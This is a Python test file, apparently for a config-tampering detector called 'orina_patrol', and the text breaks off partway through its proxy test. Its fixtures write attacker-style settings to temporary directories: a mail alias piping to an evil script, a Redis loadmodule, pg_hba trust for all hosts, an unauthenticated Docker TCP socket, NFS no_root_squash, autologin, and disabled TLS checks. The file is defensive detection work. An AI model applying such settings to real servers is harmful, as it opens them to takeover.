    def test_fail2ban_config_unregistered(self):
        # ignoreip 拡大、actionban 書き換え、failregex
        # 書き換えは boundary。登録済みだけ、コメント、
        # 秘密を含む行、拾われない拡張子、減った分、登録が
        # 無い旧 baseline は沈黙する。FIFO は UNKNOWN、
        # 名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            base = os.path.join(root, "etc", "fail2ban")
            jail_d = os.path.join(base, "jail.d")
            action_d = os.path.join(base, "action.d")
            filter_d = os.path.join(base, "filter.d")
            for d in (jail_d, action_d, filter_d):
                os.makedirs(d)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_fail2ban_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            jail = put(base, "jail.local",
                       "[sshd]\nenabled = true\n"
                       "ignoreip = 127.0.0.1\n"
                       "mail_password = aaaa\n")
            put(action_d, "custom.conf",
                "[Definition]\nactionban = /bin/true\n")
            put(filter_d, "sshd.conf",
                "[Definition]\nfailregex = Failed .*\n")
            put(jail_d, "README.txt", "note\n")
            check = orina_patrol.check_fail2ban_config
            write_baseline(
                guardian.fail2ban_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(base, "jail.local",
                "# changed\n[sshd]\nenabled = true\n"
                "ignoreip = 127.0.0.1\n"
                "mail_password = bbbb\n")
            put(jail_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(base, "jail.local",
                "[sshd]\nenabled = true\n"
                "ignoreip = 0.0.0.0/0\n")
            put(action_d, "custom.conf",
                "[Definition]\n"
                "actionban = evil-marker\n")
            put(filter_d, "sshd.conf",
                "[Definition]\nfailregex = never-match\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-FAIL2BAN-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(jail)
            put(action_d, "custom.conf",
                "[Definition]\nactionban = /bin/true\n")
            put(filter_d, "sshd.conf",
                "[Definition]\nfailregex = Failed .*\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(jail_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-FAIL2BAN-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-FAIL2BAN-CONFIG-NEW",
                    "R-ORINA-FAIL2BAN-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)


    def test_cloud_init_config_unregistered(self):
        # runcmd 追加、ssh_pwauth 有効化、users 追加は
        # boundary。登録済みだけ、コメント、秘密を含む行、
        # write_files の content 配下、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            base = os.path.join(root, "etc", "cloud")
            cfg_d = os.path.join(base, "cloud.cfg.d")
            os.makedirs(cfg_d)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_cloud_init_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(base, "cloud.cfg",
                       "ssh_pwauth: false\n"
                       "runcmd:\n"
                       "  - /bin/true\n"
                       "write_files:\n"
                       "  - path: /etc/motd\n"
                       "    content: |\n"
                       "      hello\n")
            put(cfg_d, "50-local.cfg",
                "users:\n  - name: alice\n")
            put(cfg_d, "README.txt", "note\n")
            check = orina_patrol.check_cloud_init_config
            write_baseline(
                guardian.cloud_init_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(base, "cloud.cfg",
                "# changed\nssh_pwauth: false\n"
                "runcmd:\n  - /bin/true\n"
                "write_files:\n  - path: /etc/motd\n"
                "    content: |\n      changed\n"
                "passwd: changed-secret\n")
            put(cfg_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(base, "cloud.cfg",
                "ssh_pwauth: true\n"
                "runcmd:\n  - evil-marker\n")
            put(cfg_d, "50-local.cfg",
                "users:\n  - name: mallory\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CLOUD-INIT-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(cfg_d, "50-local.cfg",
                "users:\n  - name: alice\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(cfg_d, "fifo.cfg"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CLOUD-INIT-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-CLOUD-INIT-CONFIG-NEW",
                    "R-ORINA-CLOUD-INIT-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_container_runtime_config_unregistered(self):
        # 認証なし TCP 公開、registry mirror 追加、署名
        # ポリシー書き換えは boundary。登録済みだけ、
        # コメント、資格情報を含む行、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            docker = os.path.join(root, "etc", "docker")
            containers = os.path.join(
                root, "etc", "containers")
            conf_d = os.path.join(
                root, "etc", "containerd", "conf.d")
            for directory in (docker, containers, conf_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_container_runtime_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(docker, "daemon.json",
                       '{"hosts": '
                       '["unix:///var/run/docker.sock"]}\n')
            put(containers, "registries.conf",
                "unqualified-search-registries = []\n")
            put(containers, "policy.json",
                '{"default": [{"type": "insecureAcceptAnything"}]}\n')
            put(conf_d, "README.txt", "note\n")
            check = orina_patrol.check_container_runtime_config
            write_baseline(
                guardian.container_runtime_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(docker, "daemon.json",
                '// changed\n{"hosts": '
                '["unix:///var/run/docker.sock"]}\n'
                '{"auth": "changed-secret"}\n')
            put(conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(docker, "daemon.json",
                '{"hosts": ["tcp://0.0.0.0:2375"]}\n')
            put(containers, "registries.conf",
                '[[registry]]\nlocation = "evil-marker"\n')
            put(containers, "policy.json",
                '{"default": [{"type": "reject"}]}\n')
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CONTAINER-RUNTIME-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(containers, "registries.conf",
                "unqualified-search-registries = []\n")
            put(containers, "policy.json",
                '{"default": [{"type": '
                '"insecureAcceptAnything"}]}\n')
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(conf_d, "fifo.toml"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-CONTAINER-RUNTIME-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-CONTAINER-RUNTIME-CONFIG-NEW",
                    "R-ORINA-CONTAINER-RUNTIME-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_mail_config_unregistered(self):
        # aliases のコマンド実行、virtual 転送先書き換え、
        # dovecot 認証設定追加は boundary。登録済みだけ、
        # コメント、資格情報を含む行、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            postfix = os.path.join(etc, "postfix")
            conf_d = os.path.join(etc, "dovecot", "conf.d")
            for directory in (postfix, conf_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_mail_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(etc, "aliases", "root: admin\n")
            put(postfix, "virtual",
                "postmaster@example.invalid admin\n")
            put(conf_d, "10-auth.conf",
                "auth_mechanisms = plain\n")
            put(conf_d, "README.txt", "note\n")
            check = orina_patrol.check_mail_config
            write_baseline(
                guardian.mail_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(etc, "aliases",
                "# changed\nroot: admin\n"
                "relay_password = changed-secret\n")
            put(conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(etc, "aliases",
                'root: "|/tmp/evil-marker"\n')
            put(postfix, "virtual",
                "postmaster@example.invalid "
                "evil-marker@example.invalid\n")
            put(conf_d, "10-auth.conf",
                "auth_mechanisms = plain\n"
                "mail_plugins = sieve\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MAIL-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(postfix, "virtual",
                "postmaster@example.invalid admin\n")
            put(conf_d, "10-auth.conf",
                "auth_mechanisms = plain\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(conf_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-MAIL-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-MAIL-CONFIG-NEW",
                    "R-ORINA-MAIL-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_web_server_config_unregistered(self):
        # nginx の proxy 先書き換え、Apache の公開範囲追加、
        # Caddy の配信先書き換えは boundary。登録済みだけ、
        # コメント、資格情報を含む行、拾われない拡張子、
        # 減った分、登録が無い旧 baseline は沈黙する。
        # FIFO は UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            nginx_conf_d = os.path.join(
                etc, "nginx", "conf.d")
            apache_sites = os.path.join(
                etc, "apache2", "sites-enabled")
            caddy = os.path.join(etc, "caddy")
            for directory in (nginx_conf_d, apache_sites,
                              caddy):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_web_server_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(nginx_conf_d, "site.conf",
                       "proxy_pass http://127.0.0.1:8080;\n")
            put(apache_sites, "site.conf",
                "<Directory /var/www>\n")
            put(caddy, "Caddyfile",
                "example.invalid {\n"
                "    reverse_proxy 127.0.0.1:8080\n}\n")
            put(nginx_conf_d, "README.txt", "note\n")
            check = orina_patrol.check_web_server_config
            write_baseline(
                guardian.web_server_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(nginx_conf_d, "site.conf",
                "# changed\n"
                "proxy_pass http://127.0.0.1:8080;\n"
                "# relay_password=example\n")
            put(nginx_conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(nginx_conf_d, "site.conf",
                "proxy_pass http://evil-marker.invalid;\n")
            put(apache_sites, "site.conf",
                "<Directory /var/www>\n"
                "    Require all granted\n")
            put(caddy, "Caddyfile",
                "example.invalid {\n"
                "    reverse_proxy evil-marker.invalid\n"
                "}\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WEB-SERVER-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(apache_sites, "site.conf",
                "<Directory /var/www>\n")
            put(caddy, "Caddyfile",
                "example.invalid {\n"
                "    reverse_proxy 127.0.0.1:8080\n}\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(
                nginx_conf_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-WEB-SERVER-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-WEB-SERVER-CONFIG-NEW",
                    "R-ORINA-WEB-SERVER-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_database_config_unregistered(self):
        # Redis の loadmodule 追加、PostgreSQL pg_hba の
        # trust 行追加、MySQL の bind-address 書き換えは
        # boundary。登録済みだけ、コメント (#・;)、
        # 資格情報を含む行、拾われない拡張子、減った分、
        # 登録が無い旧 baseline は沈黙する。FIFO は
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            redis = os.path.join(etc, "redis")
            pg_main = os.path.join(
                etc, "postgresql", "16", "main")
            mysql_conf_d = os.path.join(
                etc, "mysql", "mysql.conf.d")
            for directory in (redis, pg_main,
                              mysql_conf_d):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_database_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(redis, "redis.conf",
                       "bind 127.0.0.1\n"
                       "protected-mode yes\n")
            put(pg_main, "pg_hba.conf",
                "host all all 127.0.0.1/32 scram-sha-256\n")
            put(mysql_conf_d, "mysqld.cnf",
                "[mysqld]\nbind-address = 127.0.0.1\n")
            put(mysql_conf_d, "README.txt", "note\n")
            check = orina_patrol.check_database_config
            write_baseline(
                guardian.database_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(redis, "redis.conf",
                "# changed\n"
                "bind 127.0.0.1\n"
                "protected-mode yes\n"
                "requirepass synthetic-example\n")
            put(mysql_conf_d, "mysqld.cnf",
                "; changed\n"
                "[mysqld]\nbind-address = 127.0.0.1\n")
            put(mysql_conf_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(redis, "redis.conf",
                "bind 127.0.0.1\n"
                "protected-mode yes\n"
                "loadmodule /tmp/evil-marker.so\n")
            put(pg_main, "pg_hba.conf",
                "host all all 127.0.0.1/32 scram-sha-256\n"
                "host all all 0.0.0.0/0 trust\n")
            put(mysql_conf_d, "mysqld.cnf",
                "[mysqld]\nbind-address = 0.0.0.0\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DATABASE-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(pg_main, "pg_hba.conf",
                "host all all 127.0.0.1/32 scram-sha-256\n")
            put(mysql_conf_d, "mysqld.cnf",
                "[mysqld]\nbind-address = 127.0.0.1\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(
                mysql_conf_d, "fifo.cnf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DATABASE-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-DATABASE-CONFIG-NEW",
                    "R-ORINA-DATABASE-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_directory_service_config_unregistered(self):
        # SSSD の ldap_uri 書き換え、Kerberos の kdc 追加、
        # LDAP クライアントの TLS_REQCERT 弱化は boundary。
        # 登録済みだけ、コメント (#・;)、資格情報を含む行、
        # 拾われない拡張子、減った分、登録が無い旧 baseline
        # は沈黙する。FIFO は UNKNOWN、名前・中身は所見へ
        # 残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            sssd = os.path.join(etc, "sssd")
            krb5_d = os.path.join(etc, "krb5.conf.d")
            ldap = os.path.join(etc, "ldap")
            for directory in (sssd, krb5_d, ldap):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_directory_service_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(sssd, "sssd.conf",
                       "[domain/example]\n"
                       "id_provider = ldap\n"
                       "ldap_uri = ldaps://ldap.example\n")
            put(etc, "krb5.conf",
                "[realms]\nEXAMPLE = { kdc = kdc.example }\n")
            put(ldap, "ldap.conf",
                "URI ldaps://ldap.example\n"
                "TLS_REQCERT demand\n")
            put(krb5_d, "README.txt", "note\n")
            check = orina_patrol.check_directory_service_config
            write_baseline(
                guardian.directory_service_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(sssd, "sssd.conf",
                "# changed\n"
                "[domain/example]\n"
                "id_provider = ldap\n"
                "ldap_uri = ldaps://ldap.example\n"
                "ldap_default_authtok = synthetic-example\n")
            put(ldap, "ldap.conf",
                "; changed\n"
                "URI ldaps://ldap.example\n"
                "TLS_REQCERT demand\n")
            put(krb5_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(sssd, "sssd.conf",
                "[domain/example]\n"
                "id_provider = ldap\n"
                "ldap_uri = ldap://evil-marker.example\n")
            put(etc, "krb5.conf",
                "[realms]\nEXAMPLE = { kdc = kdc.example }\n"
                "OTHER = { kdc = evil-marker.example }\n")
            put(ldap, "ldap.conf",
                "URI ldaps://ldap.example\n"
                "TLS_REQCERT never\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DIRECTORY-SERVICE-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 3)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(etc, "krb5.conf",
                "[realms]\nEXAMPLE = { kdc = kdc.example }\n")
            put(ldap, "ldap.conf",
                "URI ldaps://ldap.example\n"
                "TLS_REQCERT demand\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(krb5_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DIRECTORY-SERVICE-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-DIRECTORY-SERVICE-CONFIG-NEW",
                    "R-ORINA-DIRECTORY-SERVICE-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_display_manager_config_unregistered(self):
        # GDM の自動ログイン有効化、SDDM の Autologin User
        # 追加、LightDM の session-setup-script 追加は
        # boundary。登録済みだけ、コメント (#・;)、
        # 資格情報を含む行、拾われない拡張子、減った分、
        # 登録が無い旧 baseline は沈黙する。FIFO は
        # UNKNOWN、名前・中身は所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            gdm3 = os.path.join(etc, "gdm3")
            sddm_d = os.path.join(etc, "sddm.conf.d")
            lightdm = os.path.join(etc, "lightdm")
            for directory in (gdm3, sddm_d, lightdm):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_display_manager_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(gdm3, "custom.conf",
                       "[daemon]\n"
                       "AutomaticLoginEnable=false\n")
            put(etc, "sddm.conf",
                "[General]\nNumlock=on\n")
            put(lightdm, "lightdm.conf",
                "[Seat:*]\n"
                "greeter-session=example-greeter\n")
            put(sddm_d, "README.txt", "note\n")
            check = orina_patrol.check_display_manager_config
            write_baseline(
                guardian.display_manager_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(gdm3, "custom.conf",
                "# changed\n"
                "[daemon]\n"
                "AutomaticLoginEnable=false\n"
                "password = synthetic-example\n")
            put(lightdm, "lightdm.conf",
                "; changed\n"
                "[Seat:*]\n"
                "greeter-session=example-greeter\n")
            put(sddm_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(gdm3, "custom.conf",
                "[daemon]\n"
                "AutomaticLoginEnable=true\n")
            put(etc, "sddm.conf",
                "[General]\nNumlock=on\n"
                "[Autologin]\nUser=evil-marker\n")
            put(lightdm, "lightdm.conf",
                "[Seat:*]\n"
                "greeter-session=example-greeter\n"
                "session-setup-script=/tmp/evil-marker\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DISPLAY-MANAGER-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 4)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(etc, "sddm.conf",
                "[General]\nNumlock=on\n")
            put(lightdm, "lightdm.conf",
                "[Seat:*]\n"
                "greeter-session=example-greeter\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(sddm_d, "fifo.conf"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-DISPLAY-MANAGER-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-DISPLAY-MANAGER-CONFIG-NEW",
                    "R-ORINA-DISPLAY-MANAGER-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_file_sharing_config_unregistered(self):
        # NFS exports の公開範囲拡大、Samba の共有追加、
        # vsftpd の匿名許可は boundary。登録済みだけ、
        # コメント (#・;)、資格情報を含む行、拾われない
        # 拡張子、減った分、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、名前・中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            exports_d = os.path.join(etc, "exports.d")
            samba = os.path.join(etc, "samba")
            for directory in (exports_d, samba):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_file_sharing_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(etc, "exports",
                       "/srv/share 192.0.2.0/24(ro)\n")
            put(samba, "smb.conf",
                "[global]\nworkgroup = EXAMPLE\n")
            put(etc, "vsftpd.conf",
                "anonymous_enable=NO\n")
            put(exports_d, "README.txt", "note\n")
            check = orina_patrol.check_file_sharing_config
            write_baseline(
                guardian.file_sharing_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(etc, "exports",
                "# changed\n"
                "/srv/share 192.0.2.0/24(ro)\n"
                "password = synthetic-example\n")
            put(samba, "smb.conf",
                "; changed\n"
                "[global]\nworkgroup = EXAMPLE\n")
            put(exports_d, "README.txt", "changed\n")
            self.assertEqual(check(baseline_path, root), [])
            put(etc, "exports",
                "/srv/share *(rw,no_root_squash)\n")
            put(samba, "smb.conf",
                "[global]\nworkgroup = EXAMPLE\n"
                "[evil-marker]\n"
                "path = /srv/evil-marker\n"
                "guest ok = yes\n")
            put(etc, "vsftpd.conf",
                "anonymous_enable=YES\n")
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-FILE-SHARING-CONFIG-NEW"])
            self.assertEqual(findings[0].count, 5)
            self.assertEqual(findings[0].verdict, "boundary")
            self.assertNotIn("evil", findings[0].summary)
            os.remove(main)
            put(samba, "smb.conf",
                "[global]\nworkgroup = EXAMPLE\n")
            put(etc, "vsftpd.conf",
                "anonymous_enable=NO\n")
            self.assertEqual(check(baseline_path, root), [])
            self.assertEqual(
                check(baseline_path,
                      os.path.join(tmp, "absent")), [])
            os.mkfifo(os.path.join(exports_d, "fifo.exports"))
            findings = check(baseline_path, root)
            self.assertEqual(
                [f.rule_id for f in findings],
                ["R-ORINA-FILE-SHARING-CONFIG-UNKNOWN"])
            with open(baseline_path, "w",
                      encoding="utf-8") as f:
                json.dump({"known_sources": []}, f)
            self.assertEqual(check(baseline_path, root), [])
            for rule_id in (
                    "R-ORINA-FILE-SHARING-CONFIG-NEW",
                    "R-ORINA-FILE-SHARING-CONFIG-UNKNOWN"):
                self.assertIn(rule_id, orina_patrol.RULES)

    def test_proxy_config_unregistered(self):
        # Squid の許可範囲拡大、HAProxy の backend 追加、
        # tinyproxy の Allow 追加は boundary。登録済みだけ、
        # コメント (#・;)、資格情報を含む行、拾われない
        # 拡張子、減った分、登録が無い旧 baseline は
        # 沈黙する。FIFO は UNKNOWN、名前・中身は
        # 所見へ残らない
        guardian = orina_patrol.guardian
        with tempfile.TemporaryDirectory() as tmp:
            root = os.path.join(tmp, "root")
            etc = os.path.join(root, "etc")
            squid = os.path.join(etc, "squid")
            conf_d = os.path.join(squid, "conf.d")
            haproxy = os.path.join(etc, "haproxy")
            tinyproxy = os.path.join(etc, "tinyproxy")
            for directory in (conf_d, haproxy, tinyproxy):
                os.makedirs(directory)
            baseline_path = os.path.join(tmp, "baseline.json")
            def write_baseline(hashes):
                with open(baseline_path, "w",
                          encoding="utf-8") as f:
                    json.dump({"known_sources": [],
                               "known_fingerprints": [],
                               "known_proxy_config":
                                   hashes}, f)
            def put(directory, name, text):
                path = os.path.join(directory, name)
                pathlib.Path(path).write_text(
                    text, encoding="utf-8")
                return path
            main = put(squid, "squid.conf",
                       "acl localnet src 192.0.2.0/24\n"
                       "http_access allow localnet\n")
            put(haproxy, "haproxy.cfg",
                "frontend web\n    bind 127.0.0.1:8080\n")
            put(tinyproxy, "tinyproxy.conf",
                "Allow 127.0.0.1\n")
            put(conf_d, "README.txt", "note\n")
            check = orina_patrol.check_proxy_config
            write_baseline(
                guardian.proxy_config_hashes(root))
            self.assertEqual(check(baseline_path, root), [])
            put(squid, "squid.conf",
                "# changed\n"
                "acl localnet src 192.0.2.0/24\n"
